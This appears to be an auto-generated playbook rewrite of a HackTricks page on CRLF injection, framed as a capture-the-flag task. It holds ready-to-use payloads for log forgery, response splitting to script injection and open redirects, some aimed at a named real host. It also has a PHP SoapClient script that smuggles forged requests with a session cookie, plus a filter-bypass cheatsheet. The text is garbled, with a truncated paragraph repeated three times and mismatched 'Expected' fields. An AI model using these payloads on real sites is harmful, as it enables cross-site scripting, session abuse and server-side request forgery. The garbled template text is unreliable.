# CRLF (%0D%0A) Injection

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4BE622C2A9C7866E`
> Repository: shishirsub10/hacktricks
> Original path: pentesting-web/crlf-0d-0a.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/crlf-0d-0a.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

HTTP Response Splitting is a security vulnerability that arises when an attacker exploits the structure of HTTP responses. This structure separates headers from the body using a specific character sequence, Carriage Return (CR) followed by Line Feed (LF), collectively termed as CRLF. If an attacker manages to insert a CRLF sequence into a response header, they can effectively manipulate the subsequent response content. This type of manipulation can lead to severe security issues, notably Cross-site Scripting (XSS).

## Concept

CRLF injection involves the insertion of CR and LF characters into user-supplied input. This action misleads the server, application, or user into interpreting the injected sequence as the end of one response and the beginning of another. While these characters are not inherently harmful, their misuse can lead to HTTP response splitting and other malicious activities.

## Objective

Reproduce the documented solution for CRLF (%0D%0A) Injection and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Example: CRLF Injection in a Log File
- Example: CRLF Injection in a Log File (command 2)
- Example: CRLF Injection in a Log File (command 3)
- An example of HTTP Response Splitting leading to Redirect

## Tools

netcat, file

## Phases

### exploitation: Example: CRLF Injection in a Log File

Example from here Consider a log file in an admin panel that follows the format: IP - Time - Visited Path. A typical entry might look like: An attacker can exploit a CRLF injection to manipulate this log. By injecting CRLF characters into the HTTP request, the attacker can alter the output stream and fabricate log entries. For instance, an injected sequence might transform the log entry into: Here, %0d and %0a represent the URL-encoded forms of CR and LF. Post-attack, the log would misleadingly

Documented artifact:
{target_ip} - 08:15 - /index.php?page=home

**Expected:** output stream and fabricate log entries.

### exploitation: Example: CRLF Injection in a Log File (command 2)

Example from here Consider a log file in an admin panel that follows the format: IP - Time - Visited Path. A typical entry might look like: An attacker can exploit a CRLF injection to manipulate this log. By injecting CRLF characters into the HTTP request, the attacker can alter the output stream and fabricate log entries. For instance, an injected sequence might transform the log entry into: Here, %0d and %0a represent the URL-encoded forms of CR and LF. Post-attack, the log would misleadingly

```bash
/index.php?page=home&%0d%0a127.0.0.1 - 08:15 - /index.php?page=home&restrictedaction=edit
```

**Expected:** output stream and fabricate log entries.

### exploitation: Example: CRLF Injection in a Log File (command 3)

Example from here Consider a log file in an admin panel that follows the format: IP - Time - Visited Path. A typical entry might look like: An attacker can exploit a CRLF injection to manipulate this log. By injecting CRLF characters into the HTTP request, the attacker can alter the output stream and fabricate log entries. For instance, an injected sequence might transform the log entry into: Here, %0d and %0a represent the URL-encoded forms of CR and LF. Post-attack, the log would misleadingly

Documented artifact:
IP - Time - Visited Path

{target_ip} - 08:15 - /index.php?page=home&
127.0.0.1 - 08:15 - /index.php?page=home&restrictedaction=edit

**Expected:** output stream and fabricate log entries.

### analysis: An example of HTTP Response Splitting leading to Redirect

From https://medium.com/bugbountywriteup/bugbounty-exploiting-crlf-injection-can-lands-into-a-nice-bounty-159525a9cb62 Browser to: And the server responses with the header: Other example: (from https://www.acunetix.com/websitesecurity/crlf-injection/)

Documented artifact:
http://www.example.com/somepage.php?page=%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0aContent-Length:%2025%0d%0a%0d%0a%3Cscript%3Ealert(1)%3C/script%3E

**Expected:** /%0d%0aLocation:%20http://myweb.com
...
Location: http://myweb.com

### analysis: In URL Path

You can send the payload inside the URL path to control the response from the server (example from here): Check more examples in: {% embed url="https://github.com/EdOverflow/bugbounty-cheatsheet/blob/master/cheatsheets/crlf.md" %}

**Expected:** http://stagecafrstore.starbucks.com/%3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert%28document.domain%29%3C/script%3E
http://stagecafrstore.starbucks.com/%3f%0D%0ALocation://x:1%0D%0AContent-Type:text/html%0D%0AX-XSS-Protection%3a0%0D%0A%0D%0A%3Cscript%3Ealert(document.domain)%3C/script%3E

### exploitation: SSRF and HTTP Request Injection via CRLF

CRLF injection can be utilized to craft and inject an entirely new HTTP request. A notable example of this is the vulnerability in PHP's SoapClient class, specifically within the user_agent parameter. By manipulating this parameter, an attacker can insert additional headers and body content, or even inject a new HTTP request entirely. Below is a PHP example demonstrating this exploitation:

```php
$target = 'http://127.0.0.1:9090/test'; 
$post_string = 'variable=post value';
$crlf = array(
    'POST /proxy HTTP/1.1',
    'Host: local.host.htb',
    'Cookie: PHPSESSID=[PHPSESSID]',
    'Content-Type: application/x-www-form-urlencoded',
    'Content-Length: '.(string)strlen($post_string),
    "\r\n",
    $post_string
);

$client = new SoapClient(null,
    array(
        'uri'=>$target,
        'location'=>$target,
        'user_agent'=>"IGN\r\n\r\n".join("\r\n",$crlf)
    )
);

# Put a netcat listener on port 9090
$client->__soapCall("test", []);
```

### exploitation: Header Injection to Request Smuggling

For more info about this technique and potential problems check the original source. You can inject essential headers to ensure the back-end keeps the connection open after responding to the initial request: Afterward, a second request can be specified. This scenario typically involves HTTP request smuggling, a technique where extra headers or body elements appended by the server post-injection can lead to various security exploits. Exploitation: 1. Malicious Prefix Injection: This method involv

**Expected:** GET /%20HTTP/1.1%0d%0aHost:%20redacted.net%0d%0aConnection:%20keep-alive%0d%0a%0d%0a HTTP/1.1

### analysis: CHEATSHEET

Cheatsheet from here

Documented artifact:
1. HTTP Response Splitting
• /%0D%0ASet-Cookie:mycookie=myvalue (Check if the response is setting this cookie)

2. CRLF chained with Open Redirect
• //www.google.com/%2F%2E%2E%0D%0AHeader-Test:test2 
• /www.google.com/%2E%2E%2F%0D%0AHeader-Test:test2
• /google.com/%2F..%0D%0AHeader-Test:test2
• /%0d%0aLocation:%20http://example.com

3. CRLF Injection to XSS
• /%0d%0aContent-Length:35%0d%0aX-XSS-Protection:0%0d%0a%0d%0a23
• /%3f%0d%0aLocation:%0d%0aContent-Type:text/html%0d%0aX-XSS-Protection%3a0%0d%0a%0d%0a%3Cscript%3Ealert%28document.domain%29%3C/script%3E

4. Filter Bypass
• %E5%98%8A = %0A = \u560a
• %E5%98%8D = %0D = \u560d
• %E5%98%BE = %3E = \u563e (>)
• %E5%98%BC = %3C = \u563c (<)
• Payload = %E5%98%8A%E5%98%8DSet-Cookie:%20test

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `pentesting-web/crlf-0d-0a.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/pentesting-web/crlf-0d-0a.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
